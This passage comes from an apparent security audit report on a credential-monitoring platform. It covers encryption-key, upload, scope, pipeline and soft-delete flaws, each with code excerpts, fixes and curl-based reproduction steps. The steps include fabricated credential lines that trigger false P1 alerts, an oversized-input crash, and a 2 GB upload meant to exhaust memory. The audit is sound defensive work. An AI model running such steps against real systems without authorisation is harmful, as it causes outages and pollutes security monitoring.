- **Issue**: `Settings.resolved_encryption_key()` returns `Fernet.generate_key()` when `DWMON_ENCRYPTION_KEY` is blank. `docker-compose.yml` sets `DWMON_ENCRYPTION_KEY: ${DWMON_ENCRYPTION_KEY:-}` for all four backend services, so an unset variable yields an empty string rather than a startup error. `get_settings()` is `lru_cache`d per process, so `api`, `scheduler`, `worker-fast`, and `worker-heavy` each derive a *different* random key, and a restart derives a new one again. There is no startup assertion, no warning log, and no key-fingerprint check.
- **Impact**: Credentials ingested by a worker are encrypted under a key the API does not hold, so `reveal` and both plaintext exports raise `ValueError("Failed to decrypt password payload")` and return HTTP 500 for every finding. On any container restart, all previously stored `password_encrypted` values and all retained encrypted artifacts become permanently unrecoverable — an irreversible loss of the platform's primary asset. Retained artifacts encrypted by one worker cannot be decrypted by another. The failure surfaces only at read time, long after the writes have been committed.
- **Proof**:
  ```python
  # backend/app/config.py
  dwmon_encryption_key: str = ""

  def resolved_encryption_key(self) -> str:
      if self.dwmon_encryption_key.strip():
          return self.dwmon_encryption_key.strip()
      # Fallback ephemeral dev key if unset in non-prod; prod must set DWMON_ENCRYPTION_KEY
      return Fernet.generate_key().decode("utf-8")
  ```
  ```python
  # backend/app/main.py:31  (api process)
  app.state.cipher = FernetPasswordCipher(cfg.resolved_encryption_key())
  # backend/app/workers/tasks.py:49  (worker process — separate key)
  ctx["cipher"] = FernetPasswordCipher(cfg.resolved_encryption_key())
  ```
  ```python
  # backend/app/security/crypto.py:30-36 — read path raises, does not degrade
  def decrypt(self, ciphertext: bytes | None) -> str:
      if not ciphertext:
          return ""
      try:
          return self._fernet.decrypt(ciphertext).decode("utf-8")
      except InvalidToken as exc:
          raise ValueError("Failed to decrypt password payload") from exc
  ```
  The comment "prod must set DWMON_ENCRYPTION_KEY" is the only control, and it is not enforced anywhere.
- **Remediation**: Remove the ephemeral fallback. Make `DWMON_ENCRYPTION_KEY` a required setting that raises at process start if missing or malformed (a `model_validator` on `Settings`, or an explicit assertion in `create_app`/`startup`). Add a key-fingerprint column or startup check that verifies the configured key can decrypt an existing canary row before accepting traffic. Additionally, drop the `:-` default in `docker-compose.yml` so an unset variable surfaces as a compose error.
- **Dynamic Test**:
  ```
  1. Start the stack with DWMON_ENCRYPTION_KEY unset:
       env -u DWMON_ENCRYPTION_KEY docker compose up -d api worker-fast
  2. Confirm no startup error:
       docker compose logs api | grep -i "encryption\|fernet"   # expect: nothing
  3. Trigger an ingest as admin (any source, or an OathNet upload):
       curl -sS -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
         -H "Authorization: Bearer $ADMIN_TOKEN" -F "file=@sample-oathnet.html"
  4. Take a finding id from GET /api/v1/findings and reveal it:
       curl -sS -X POST http://localhost:8000/api/v1/findings/$FID/reveal \
         -H "Authorization: Bearer $ADMIN_TOKEN"
     Expected (vulnerable): HTTP 500 with "Failed to decrypt password payload".
  5. Restart only the api container and repeat step 4:
       docker compose restart api
     Expected (vulnerable): HTTP 500 for every previously stored finding — the key changed.
  6. Confirm the writes were accepted without complaint by checking run status:
       curl -sS http://localhost:8000/api/v1/runs -H "Authorization: Bearer $ADMIN_TOKEN"
     Expected (vulnerable): run status "succeeded", new_rows > 0.
  ```

---

##### Manual upload injects fabricated findings and P1 alerts with no audit trail and no size limit — Business Logic

- **Source scan**: Business logic scan
- **Classification**: Vulnerable
- **Endpoint / File**: `POST /api/v1/uploads/oathnet-html` — `backend/app/api/pipeline_routers.py:345-381`; `backend/app/collectors/manual_upload.py:84-118`; `backend/app/pipeline/runner.py:187-189,250-251,307-315`
- **Severity rationale**: High. An Analyst can manufacture a permanent `p1_candidate` finding for an arbitrary high-value identity, fire a critical in-app notification, and emit an ECS/OCSF/dwmon event to the SIEM — with no audit record of who submitted it. This corrupts both the monitoring record and the downstream IR signal, and it is also an unbounded-memory DoS against a directly published API port.
- **Business Rule Violated**: Analyst-supplied content must be attributable, size-bounded, and must not be able to manufacture confirmed-scope alerts without provenance. AGENTS.md §1 requires soft-delete/audit discipline and passive collection only; AGENTS.md §3 requires artifact retention to be size-bounded.
- **Issue**: The route binds `_user` but never uses it and writes no `AuditEvent`. It calls `runner.run_source(..., dry_run=False)` with `config_override={"filename": ..., "content_bytes": content}` where `content = await file.read()` — an unbounded read with no `max_bytes`, no streaming, and no content-type check. `ManualUploadCollector.collect` branches on `filename.lower().endswith(".html") or "data-stealer-results" in text`; anything else is parsed line-by-line as ULP by `parse_ulp_line`, so the "OathNet HTML" endpoint accepts arbitrary `host:user:pass` text. Ingested findings get `verification_status="unverified"` and an auto-computed severity, and any `p1_candidate` immediately fires a critical notification and a Redis/webhook event.
- **Impact**: Any Analyst can fabricate a credential for an arbitrary high-value identity — e.g. a ULP line `https://identity.example.com:ceo@example.com:Summer2026!` classifies as `company_email` + `leaked` on a `SENSITIVE_HOST_RE` host, yielding `p1_candidate`. This creates a permanent, deduplicated finding in the monitoring record, a critical in-app notification, and an ECS/OCSF/dwmon event to the SIEM — with no audit record of who submitted it and no way to distinguish it from a genuine Telegram or Secretline observation beyond the generic `source_label` of `"Manual: ulp upload"`. The same endpoint is an unbounded-memory DoS: `api:8000` is published directly in `docker-compose.yml`, bypassing nginx's default 1 MB `client_max_body_size`, and the whole body is held in memory and then again as a `FetchArtifact`.
- **Proof**:
  ```python
  # backend/app/api/pipeline_routers.py:345-381 — _user unused, no audit, unbounded read
  async def upload_oathnet_html(
      request: Request,
      file: UploadFile = File(...),
      _user: User = Depends(require_roles(Role.ADMIN, Role.ANALYST, scope="findings:write")),
      session: AsyncSession = Depends(get_session),
      ...
  ) -> PipelineRunOut:
      ...
      content = await file.read()                       # no size cap
      runner = _build_runner(request, session, settings, cipher)
      run = await runner.run_source(
          src.id, trigger="manual", dry_run=False,     # full ingest, not a preview
          config_override={"filename": file.filename or "upload.html", "content_bytes": content},
      )
      await session.commit()
      return PipelineRunOut.model_validate(run)         # no AuditEvent anywhere
  ```
  ```python
  # backend/app/collectors/manual_upload.py:94-111 — non-HTML falls through to ULP parsing
  if filename.lower().endswith(".html") or "data-stealer-results" in text:
      observations = self.parse_oathnet_html(text, filename=filename)
  else:
      observations = []
      for ln in text.splitlines():
          parsed = parse_ulp_line(ln)                  # arbitrary host:user:pass accepted
  ```
  ```python
  # backend/app/pipeline/runner.py:307-315 — fabricated P1 fires a critical alert + SIEM event
  await self._publisher.publish_finding("dwmon.finding.created", dto, rule.output_settings)
  if f.severity == Severity.P1_CANDIDATE.value:
      await self._notifications.notify(level="critical",
          title=f"New P1 candidate: {f.username}", ...)
  ```
  `docker-compose.yml` publishes `ports: - "8000:8000"` on `api`, so the nginx body limit does not apply to a direct API client.
- **Remediation**: Enforce an explicit upload size limit (`await file.read(MAX_UPLOAD_BYTES)` plus a `Content-Length` check) and stream to the disk-backed scratch directory rather than memory. Restrict the accepted content to OathNet HTML (drop or explicitly gate the ULP branch behind a separate, admin-only endpoint). Write an `AuditEvent` with `action="manual_upload"`, `actor=user.username`, the filename, SHA-256, and size. Tag manually uploaded findings with a distinct provenance field (e.g. `legacy_metadata["uploaded_by"]`) and suppress automatic `p1_candidate` notification/SIEM publishing for unverified manual uploads, or require analyst confirmation first.
- **Dynamic Test**:
  ```
  1. As Analyst, create a one-line ULP file (note: not HTML):
       printf 'https://identity.example.com:ceo@example.com:Summer2026!\n' > /tmp/fake.txt
  2. Upload it to the "OathNet HTML" endpoint:
       curl -sS -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
         -H "Authorization: Bearer $ANALYST_TOKEN" -F "file=@/tmp/fake.txt"
     Expected (vulnerable): HTTP 200 with a run whose metrics.new_rows >= 1.
  3. Confirm the fabricated finding exists at P1 severity:
       curl -sS "http://localhost:8000/api/v1/findings?username=ceo@example.com" \
         -H "Authorization: Bearer $ANALYST_TOKEN" | jq '.items[0] | {severity, verification_status, source_label}'
     Expected (vulnerable): severity "p1_candidate", source_label "Manual: ulp upload".
  4. Confirm a critical notification was generated:
       curl -sS "http://localhost:8000/api/v1/notifications?unread_only=true" \
         -H "Authorization: Bearer $ANALYST_TOKEN" | jq '.items[0].title'
     Expected (vulnerable): "New P1 candidate: ceo@example.com".
  5. Confirm no audit record of the upload:
       curl -sS http://localhost:8000/api/v1/audit -H "Authorization: Bearer $ADMIN_TOKEN" \
         | jq '.items[] | select(.action | test("upload"; "i"))'
     Expected (vulnerable): empty.
  6. Confirm the unbounded read (direct to port 8000, bypassing nginx):
       head -c 2000000000 /dev/urandom > /tmp/big.bin
       curl -sS -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
         -H "Authorization: Bearer $ANALYST_TOKEN" -F "file=@/tmp/big.bin"
     Expected (vulnerable): the API process RSS grows by ~2 GB; no 413.
  ```
- **Cross-reference**: the same endpoint is separately reported by File upload scan for missing filename/extension/content-type validation (finding #32) and by Authorization scan for performing an Admin-only source creation under an Analyst guard (finding #33). The three findings have distinct remediations and are kept separate.

---

##### Admin-configured `company_domains` is ignored by severity classification and by Telegram/Secretline scope filters — Business Logic

- **Source scan**: Business logic scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/domain/classifiers.py:158-174,100-118`; `backend/app/collectors/telegram_channel.py:165`; `backend/app/collectors/custom/secretline.py:93`; `backend/app/pipeline/runner.py:104-106,188-189`; `backend/app/collectors/base.py:48-56` — `PATCH /api/v1/settings` (scope configuration) → `POST /api/v1/sources/{id}/run` (collection) → `GET /api/v1/findings` (severity)
- **Severity rationale**: High. This is a silent, total failure of the platform's core detection function for exactly the assets it exists to protect. The Settings UI and the audit log both record the scope change as effective, so operators believe a newly scoped domain is monitored when it is not. It is also bidirectional: de-scoping a domain does not stop Telegram/Secretline from continuing to harvest it.
- **Business Rule Violated**: AGENTS.md §1 designates `COMPANY_DOMAINS` as the authoritative authorized-scope list, "managed in PostgreSQL `scope_rules`, editable in UI Settings with audit logging". A single configured scope rule must govern collection filtering and severity assignment for every source.
- **Issue**: The configured scope is threaded into `classify_identity` but not into the two places that matter most:
  1. `classify_severity(identity_class, pw_status, domain)` takes no `company_domains` parameter and hard-codes `is_company_host(domain, DEFAULT_COMPANY_DOMAINS)`. `PipelineRunner` calls it as `classify_severity(ic, pw_stat, norm_dom)` — the configured scope is available in `company_domains` but is not passed. `ReclassifyService.reclassify_all` has the same omission.
  2. `matches_scope_target(host, username)` is called with no `company_domains` or `exclusion_patterns` argument in both `TelegramChannelCollector.extract_and_scan` and `SecretlineCollector.parse_hit_lines`, so both fall back to `DEFAULT_COMPANY_DOMAINS` and `DEFAULT_EXCLUSION_PATTERNS`. Neither collector receives the scope rule from `PipelineRunner` — the `CollectorPlugin.collect` signature is `(config, checkpoint, dry_run)` with no scope parameter.
- **Impact**: An admin who adds a newly acquired subsidiary domain (say `other.example`) to Settings and expects it to be monitored gets a silently broken result: Telegram and Secretline observations for `other.example` are dropped before ingest and never appear at all, and any `other.example` finding that arrives via another path (manual upload, `web_bs4`, `migrate-csv`) is classified as `p3` instead of `p1_candidate` because `is_company_host` returns `False` against the hard-coded defaults. The Settings UI and the audit log both record the scope change as effective, so operators believe the domain is monitored when it is not — a silent monitoring blind spot. The same asymmetry applies in reverse: removing a domain from Settings does not stop Telegram/Secretline from collecting it, so a de-scoped domain continues to be harvested.
- **Proof**:
  ```python
  # backend/app/domain/classifiers.py:158-174 — hard-coded defaults inside the classifier
  def classify_severity(identity_class, pw_status, domain) -> Severity:
      """Assign initial severity; confirmed validity stays P2+ until IAM proof."""
      if pw_status == PasswordStatus.NONE:
          return Severity.INFO
      if pw_status == PasswordStatus.PARTIAL:
          return Severity.P3
      if identity_class in (IdentityClass.COMPANY_EMAIL, IdentityClass.COMPANY_LOCAL):
          if SENSITIVE_HOST_RE.search(domain) or is_company_host(domain, DEFAULT_COMPANY_DOMAINS):
              return Severity.P1_CANDIDATE          # <- DEFAULT, not the configured scope
          return Severity.P2
      ...
  ```
  ```python
  # backend/app/pipeline/runner.py:104-106, 188-189 — scope is loaded but not forwarded
  rule = await self._scope.get_or_create_default()
  company_domains = tuple(rule.company_domains)      # available...
  ...
  ic = classify_identity(norm_dom, obs.username, company_domains)   # ...used here
  sev = classify_severity(ic, pw_stat, norm_dom)                     # but NOT here
  ```
  ```python
  # backend/app/collectors/telegram_channel.py:165 — scope filter with defaults
  if not matches_scope_target(host, username):       # no company_domains argument
      continue
  # backend/app/collectors/custom/secretline.py:93 — same
  if not matches_scope_target(host, username):
      continue
  ```
  ```python
  # backend/app/domain/classifiers.py:100-105 — the defaults the collectors silently use
  def matches_scope_target(
      host: str,
      username: str,
      company_domains: Iterable[str] = DEFAULT_COMPANY_DOMAINS,
      exclusion_patterns: Iterable[str] = DEFAULT_EXCLUSION_PATTERNS,
  ) -> bool:
  ```
  The `CollectorPlugin` protocol in `backend/app/collectors/base.py:48-56` has no scope parameter, so there is no plumbing for the collectors to receive the configured rule at all.
- **Remediation**: Add a required `company_domains: Iterable[str]` parameter to `classify_severity` and pass `company_domains` from both `PipelineRunner.run_source` and `ReclassifyService.reclassify_all`; add a regression test asserting that a domain present only in `scope_rules` reaches `p1_candidate`. Extend the `CollectorPlugin.collect` signature to accept the resolved scope rule (or a `ScopeContext` value object) and pass `rule.company_domains` / `rule.exclusion_patterns` into `matches_scope_target` in `telegram_channel.py` and `secretline.py`. Remove the `DEFAULT_*` default arguments from `matches_scope_target` and `is_third_party` so an omitted scope is a type error rather than a silent fallback.
- **Dynamic Test**:
  ```
  1. As Admin, add a new monitored domain and confirm it is persisted and audited:
       curl -sS -X PATCH http://localhost:8000/api/v1/settings \
         -H "Authorization: Bearer $ADMIN_TOKEN" -H "Content-Type: application/json" \
         -d '{"company_domains":["example.com","example.net","example.org","other.example"]}' | jq '.company_domains'
     Expected: other.example present.
  2. Ingest a other.example credential via manual upload (bypasses the Telegram scope filter):
       printf 'https://portal.other.example:admin@other.example:CorrectHorse1!\n' > /tmp/other.txt
       curl -sS -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
         -H "Authorization: Bearer $ANALYST_TOKEN" -F "file=@/tmp/other.txt"
  3. Inspect the resulting classification:
       curl -sS "http://localhost:8000/api/v1/findings?domain=other.example" \
         -H "Authorization: Bearer $ANALYST_TOKEN" \
         | jq '.items[0] | {identity_class, severity, password_status}'
     Expected (vulnerable): identity_class "company_email" (correct, from the configured scope)
     but severity "p2" instead of "p1_candidate" — classify_severity used DEFAULT_COMPANY_DOMAINS.
  4. Confirm reclassify does not fix it either (same omission):
       curl -sS -X POST http://localhost:8000/api/v1/settings/reclassify -H "Authorization: Bearer $ADMIN_TOKEN"
       curl -sS "http://localhost:8000/api/v1/findings?domain=other.example" \
         -H "Authorization: Bearer $ANALYST_TOKEN" | jq '.items[0].severity'
     Expected (vulnerable): still "p2".
  5. Confirm the Telegram collector drops other.example entirely. Point a telegram_channel source
     at a channel containing a other.example ULP line and run it:
       curl -sS -X POST http://localhost:8000/api/v1/sources/$TG_SOURCE_ID/run \
         -H "Authorization: Bearer $ADMIN_TOKEN"
       curl -sS "http://localhost:8000/api/v1/findings?domain=other.example&source_label=Telegram:%20channel%20drop" \
         -H "Authorization: Bearer $ANALYST_TOKEN" | jq '.total'
     Expected (vulnerable): 0 — matches_scope_target used DEFAULT_COMPANY_DOMAINS and dropped it.
  6. Control: repeat step 5 with an example.com line and confirm it IS collected,
     proving the filter is active and only the configured-scope plumbing is missing.
  ```

---

##### No failure isolation between pipeline stages — one bad observation or webhook failure discards the whole run — Business Logic

- **Source scan**: Business logic scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/pipeline/runner.py:108-333`; `backend/app/publishers/sinks.py:41-47,74-79`; `backend/app/db/models.py:188-201`; `backend/app/collectors/base.py:77-92`; `backend/app/api/pipeline_routers.py:239-244,256-262` — `POST /api/v1/sources/{source_id}/run`, `POST /api/v1/uploads/oathnet-html`, ARQ job `run_source_job`
- **Severity rationale**: High. Ranked last within the High tier because its primary impact is availability and monitoring-coverage rather than direct confidentiality, but it is a platform-wide denial of collection: a misconfigured or briefly unavailable SIEM webhook makes the platform unable to ingest anything at all, and a single malformed dump line permanently blocks a source. It also discards P1-candidate notifications that were already raised inside the same transaction.
- **Business Rule Violated**: Successfully ingested findings must survive downstream failures. Per-observation and per-sink errors must be isolated so that one malformed record or one unavailable SIEM cannot discard an entire collection run.
- **Issue**: Only the FETCH stage is wrapped in `try/except`. PROCESS, INGEST, and OUTPUT run unguarded inside a single database transaction, and both callers (`trigger_source_run` and `run_source_job`) commit only after `run_source` returns. Any exception in stages 2–4 therefore rolls back every `Finding`, `Account`, `PipelineRun`, `RunStage`, `Artifact`, and `Notification` row created during the run, and leaves `source.checkpoint` unadvanced. Three concrete triggers exist in the code:
  1. **PROCESS**: `is_excluded_match` calls `re.compile(p, re.I)` for each admin-supplied exclusion pattern; an invalid pattern raises `re.error` (see finding #23).
  2. **INGEST**: untrusted dump content is written to fixed-width columns with no length validation. `Finding.domain` is `String(255)`, `Finding.password_masked` is `String(512)`, `Finding.username` is `String(320)`, and `parse_ulp_line` caps only the username at 254. A host longer than 255 characters or a password longer than 512 characters raises `DataError` on PostgreSQL, aborting the run.
  3. **OUTPUT**: `WebhookPublisher.publish` calls `resp.raise_for_status()` with no try/except, so a single 4xx/5xx or timeout from the configured SIEM endpoint aborts the run after ingest has already succeeded.
- **Impact**: A single malformed line in a multi-GB Telegram or Secretline dump permanently blocks collection for that source: the run fails, nothing is committed, the checkpoint never advances, and the scheduler retries the same failing input indefinitely (finding #29). A misconfigured or briefly unavailable SIEM webhook makes the platform unable to ingest anything at all — the pipeline treats a downstream observability sink as a hard dependency of data ingestion, so an outage in the SIEM becomes an outage in credential monitoring. Because P1-candidate notifications are created inside the same transaction as the findings, a webhook failure part-way through the output loop also discards the critical alerts already raised for earlier findings in that run. The failure is invisible to the analyst until they notice the absence of new findings.
- **Proof**:
  ```python
  # backend/app/pipeline/runner.py:130-145 — only FETCH is guarded
  except Exception as exc:
      await self._finish_stage(fetch_stage, StageStatus.FAILED, {}, f"{type(exc).__name__}: {exc}")
      ...
      return run

  # backend/app/pipeline/runner.py:147-168 — PROCESS unguarded; re.error escapes
  proc_stage = await self._start_stage(run.id, StageName.PROCESS)
  for obs in col_res.observations:
      norm_dom, src_url = normalize_domain_and_url(obs.domain, obs.source_url)
      ...
      if is_excluded_match(norm_dom, obs.username, exclusions):   # re.compile may raise
          rejected += 1
          continue

  # backend/app/pipeline/runner.py:170-263 — INGEST unguarded; DataError escapes
  ing_stage = await self._start_stage(run.id, StageName.INGEST)
  for obs, norm_dom, src_url, dedupe_key in accepted:
      ...
      finding = Finding(..., domain=norm_dom, ..., password_masked=mask_password(obs.password), ...)
      await self._findings.add(finding)                          # no per-row try/except

  # backend/app/pipeline/runner.py:283-320 — OUTPUT unguarded; webhook errors escape
  for f in created_findings:
      ...
      await self._publisher.publish_finding("dwmon.finding.created", dto, rule.output_settings)
  ```
  ```python
  # backend/app/publishers/sinks.py:41-47 — raise_for_status with no isolation
  async def publish(self, url: str, payload: dict[str, Any]) -> None:
      ...
      resp = await client.post(url, json=payload)
      resp.raise_for_status()          # aborts the whole ingest transaction
  ```
  ```python
  # backend/app/db/models.py:188-201 — fixed-width columns fed by untrusted content
  domain: Mapped[str] = mapped_column(String(255), nullable=False, index=True)
  username: Mapped[str] = mapped_column(String(320), nullable=False)
  password_masked: Mapped[str] = mapped_column(String(512), nullable=False, default="")
  ```
  ```python
  # backend/app/collectors/base.py:87-91 — only the username is length-capped
  host, _ = normalize_domain_and_url(url_part, None)
  user = user.strip()
  if not host or not user or len(user) > 254:
      return None                       # host and password lengths unbounded
  ```
  ```python
  # backend/app/api/pipeline_routers.py:256-262 — commit happens only on success
  try:
      run = await runner.run_source(source_id, trigger="manual", dry_run=False)
      await session.commit()
  except LookupError as exc:
      raise HTTPException(status_code=404, detail=str(exc)) from exc
  # any other exception => no commit => full rollback => HTTP 500
  ```
- **Remediation**: Wrap each stage in its own `try/except` that records a `StageStatus.FAILED` (or `PARTIAL`) `RunStage` and continues where safe. Wrap the per-observation INGEST body in a `try/except` that increments a `rejected_oversize` / `errors` metric and skips the offending observation rather than aborting. Validate and truncate field lengths before constructing the `Finding` (`domain[:255]`, `password_masked[:512]`, `username[:320]`), or widen the columns. Isolate each sink in `CompositePublisher._dispatch` with a `try/except` that logs and records a `publish_failures` metric, and never let a webhook failure roll back ingest. Consider committing findings in a separate transaction from publishing, or using a transactional outbox so downstream delivery is retried independently. Use `run_status = PARTIAL` for runs that ingested but failed to publish.
- **Dynamic Test**:
  ```
  --- Trigger A: oversized observation aborts ingest ---
  1. Craft a ULP file with one normal line and one 300-character host:
       python3 - <<'EOF'
       print("https://identity.example.com:ceo@example.com:ValidPass123!")
       print("https://" + "a"*300 + ".com:user@example.com:ValidPass123!")
       EOF
       > /tmp/oversize.txt
  2. Upload it:
       curl -sS -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
         -H "Authorization: Bearer $ANALYST_TOKEN" -F "file=@/tmp/oversize.txt" -i | head -1
     Expected (vulnerable): HTTP 500 (DataError), not a partial success.
  3. Confirm the *valid* first line was also discarded:
       curl -sS "http://localhost:8000/api/v1/findings?username=ceo@example.com" \
         -H "Authorization: Bearer $ANALYST_TOKEN" | jq '.total'
     Expected (vulnerable): 0 — the whole transaction rolled back.
  4. Confirm no run row survives:
       curl -sS "http://localhost:8000/api/v1/runs?limit=5" -H "Authorization: Bearer $ANALYST_TOKEN" | jq '.total'

  --- Trigger B: SIEM webhook failure discards ingested findings ---
  5. Configure a webhook that always returns 500:
       curl -sS -X PATCH http://localhost:8000/api/v1/settings \
         -H "Authorization: Bearer $ADMIN_TOKEN" -H "Content-Type: application/json" \
         -d '{"output_settings":{"redis_streams_enabled":true,"webhook_enabled":true,\
              "webhook_url":"http://host.docker.internal:9099/always500","event_schema":"dwmon"}}'
  6. Upload a single valid credential:
       printf 'https://identity.example.com:cfo@example.com:ValidPass123!\n' > /tmp/one.txt
       curl -sS -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
         -H "Authorization: Bearer $ANALYST_TOKEN" -F "file=@/tmp/one.txt" -i | head -1
     Expected (vulnerable): HTTP 500.
  7. Confirm the finding was NOT persisted despite ingest having succeeded:
       curl -sS "http://localhost:8000/api/v1/findings?username=cfo@example.com" \
         -H "Authorization: Bearer $ANALYST_TOKEN" | jq '.total'
     Expected (vulnerable): 0.
  8. Confirm no P1 notification survived either:
       curl -sS "http://localhost:8000/api/v1/notifications?unread_only=true" \
         -H "Authorization: Bearer $ANALYST_TOKEN" \
         | jq '[.items[] | select(.title | test("cfo@example.com"))] | length'
     Expected (vulnerable): 0.
  9. Control: disable the webhook and repeat step 6; the finding is now persisted.
  ```

---

#### Medium

##### Soft-deleted findings remain revealable, listable, and counted — Business Logic / IDOR

- **Source scan**: Business logic scan (Exploitable) and IDOR scan (two Likely Vulnerable entries) — reconciled
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/services/triage_service.py:33-46,85-103`; `backend/app/api/routers.py:272-323,420-456`; `backend/app/pipeline/runner.py:211`; `backend/app/repositories/sqlalchemy.py:139-140,146-196` — `POST /api/v1/findings/{id}/reveal`, `GET /api/v1/findings?include_deleted=true`, `GET /api/v1/findings/{id}`, `GET /api/v1/accounts/{id}`
- **Severity rationale**: Medium, ranked first within the tier on confidentiality impact because it defeats the platform's only "remove this from analyst reach" control. A finding removed for sensitivity (a personal account, a third-party individual's credential, a finding under legal hold) remains fully revealable in plaintext by any Analyst and enumerable in masked form by any `read_only` user.
- **Business Rule Violated**: AGENTS.md §1: "Never hard-delete findings. Triage removals set `deleted_at` with a required reason and log to `audit_events`." The intent of soft delete is to remove a finding from analyst reach while preserving the record; a soft-deleted finding must therefore not be revealable or enumerable, and must not contribute to aggregate counts.
- **Issue**: Three separate gaps:
  1. `TriageService.reveal_password` calls `_get_or_raise` (which only checks existence) and decrypts unconditionally — it never inspects `deleted_at`. A soft-deleted finding's plaintext password is fully recoverable.
  2. `include_deleted` on `GET /findings` is a plain `bool` query parameter with no role gate, so a Read-only user can enumerate soft-deleted findings and their masked passwords, `delete_reason`, and `legacy_metadata`. `GET /findings/{id}` also returns soft-deleted rows to any authenticated user with no `include_deleted` parameter at all — unlike the collection endpoint, which applies `Finding.deleted_at.is_(None)` unless `include_deleted=true` (`sqlalchemy.py:150-151`).
  3. `soft_delete_finding` sets `deleted_at` but never decrements `Account.finding_count` or recomputes `Account.highest_severity`. `list_by_account` filters `deleted_at IS NULL`, so the account detail page shows a finding count that disagrees with the findings it lists. Only a manual `POST /settings/reclassify` reconciles the two.
- **Impact**: A finding an analyst deliberately removed — because it was a false positive, a duplicate, out of scope, or legally sensitive — remains fully accessible: its plaintext password can be revealed by any Analyst, and its metadata can be enumerated by any Read-only user. If the reason for soft deletion was sensitivity, the removal provides no actual protection. The inflated `Account.finding_count` and stale `highest_severity` also corrupt the Accounts view and its `finding_count` / `highest_severity` sort order, so an account whose only P1 was triaged out still sorts as a P1 account. IDs are UUIDv4 and therefore not enumerable, but they are disclosed through `/findings`, `/notifications`, `/audit`, and exports.
- **Proof**:
  ```python
  # backend/app/services/triage_service.py:27-46 — no deleted_at check before decrypting
  async def _get_or_raise(self, finding_id: UUID) -> Finding:
      finding = await self._findings.get_by_id(finding_id)
      if finding is None:
          raise LookupError(f"Finding {finding_id} not found")
      return finding

  async def reveal_password(self, finding_id: UUID, actor: str) -> str:
      finding = await self._get_or_raise(finding_id)          # deleted_at never read
      plaintext = self._cipher.decrypt(finding.password_encrypted)
      await self._audit.add(AuditEvent(actor=actor, action="reveal_password", ...))
      await self._session.flush()
      return plaintext
  ```
  ```python
  # backend/app/api/routers.py:281, 314-323 — include_deleted ungated; detail ungated
  include_deleted: bool = False,
  ...
  _user: User = Depends(get_current_user),        # any role, including read_only
  ...
  async def get_finding(finding_id: UUID, _user: User = Depends(get_current_user), ...):
      row = await SqlAlchemyFindingRepository(session).get_by_id(finding_id)
      if row is None:
          raise HTTPException(status_code=404, detail="Finding not found")
      return FindingOut.model_validate(row)       # deleted rows returned
  ```
  ```python
  # backend/app/repositories/sqlalchemy.py:139-140 vs 150-151 — detail and collection disagree
  async def get_by_id(self, finding_id: UUID) -> Finding | None:
      return await self._s.get(Finding, finding_id)          # no deleted_at filter
  ...
  if not flt.include_deleted:
      conditions.append(Finding.deleted_at.is_(None))        # collection enforces it
  ```
  ```python
  # backend/app/services/triage_service.py:85-103 — soft delete does not touch the account
  async def soft_delete_finding(self, finding_id: UUID, actor: str, reason: str) -> Finding:
      ...
      if finding.deleted_at is None:
          finding.deleted_at = datetime.now(UTC)
          finding.delete_reason = clean_reason
          await self._audit.add(AuditEvent(..., action="soft_delete", ...))
      return finding                                # Account.finding_count untouched

  # backend/app/pipeline/runner.py:211 — the counter is only ever incremented
  acc.finding_count += 1
  ```
  `frontend/src/pages/FindingsPage.tsx:566-576` renders the "Include deleted" checkbox with no `canTriage`/`isAdmin` guard, confirming the gap is not closed client-side either.
- **Remediation**:
  - In `reveal_password`, raise `LookupError` (or a dedicated 409) when `finding.deleted_at is not None`, or require an explicit `include_deleted=true` query parameter plus Admin role.
  - Gate `include_deleted` behind `require_roles(Role.ADMIN, Role.ANALYST)` — the same boundary as `findings:write` — and apply the same gate to `GET /findings/{id}` for deleted rows:
    ```python
    if include_deleted and Role(user.role) not in (Role.ADMIN, Role.ANALYST):
        raise HTTPException(status_code=403, detail="Insufficient permissions")
    ```
  - In `soft_delete_finding` and `restore_finding`, decrement/increment `Account.finding_count` and recompute `Account.highest_severity` from the remaining active findings within the same transaction; alternatively derive both fields with a SQL aggregate at read time instead of maintaining denormalised counters.
  - If exposing deleted findings to read-only users is intentional, document it explicitly and record it in `sast/architecture.md`; today the collection endpoint and the detail endpoint disagree.
- **Dynamic Test**:
  ```
  1. As Analyst, soft-delete a finding with a known plaintext password:
       FID=$(curl -sS "http://localhost:8000/api/v1/findings?password_status=leaked&limit=1" \
         -H "Authorization: Bearer $ANALYST_TOKEN" | jq -r '.items[0].id')
       ACC=$(curl -sS http://localhost:8000/api/v1/findings/$FID -H "Authorization: Bearer $ANALYST_TOKEN" | jq -r .account_id)
       curl -sS -X DELETE http://localhost:8000/api/v1/findings/$FID \
         -H "Authorization: Bearer $ANALYST_TOKEN" -H "Content-Type: application/json" \
         -d '{"reason":"out of scope"}' | jq '{deleted_at, delete_reason}'
     Expected: deleted_at set.
  2. Reveal the soft-deleted finding's plaintext password:
       curl -sS -X POST http://localhost:8000/api/v1/findings/$FID/reveal \
         -H "Authorization: Bearer $ANALYST_TOKEN"
     Expected (vulnerable): HTTP 200 with the plaintext password.
  3. As a Read-only user, enumerate soft-deleted findings:
       curl -sS "http://localhost:8000/api/v1/findings?include_deleted=true&limit=5" \
         -H "Authorization: Bearer $READONLY_TOKEN" | jq '.items[] | select(.deleted_at != null) | {username, password_masked, delete_reason}'
     Expected (vulnerable): soft-deleted rows returned to a read-only principal.
  4. Fetch the deleted finding directly (no include_deleted parameter needed):
       curl -sS http://localhost:8000/api/v1/findings/$FID -H "Authorization: Bearer $READONLY_TOKEN" \
         | jq '{username, deleted_at, delete_reason}'
     Expected (vulnerable): HTTP 200 with the deleted row.
  5. Confirm the account counter was not decremented:
       curl -sS http://localhost:8000/api/v1/accounts/$ACC -H "Authorization: Bearer $READONLY_TOKEN" \
         | jq '{count: .account.finding_count, listed: (.findings | length)}'
     Expected (vulnerable): count > listed — the roll-up disagrees with the list.
  6. Confirm the counter is only fixed by a manual reclassify:
       curl -sS -X POST http://localhost:8000/api/v1/settings/reclassify -H "Authorization: Bearer $ADMIN_TOKEN"
  ```

---

##### `GET /api/v1/settings` discloses the SIEM webhook destination and monitoring scope to every authenticated principal — IDOR / Missing Auth

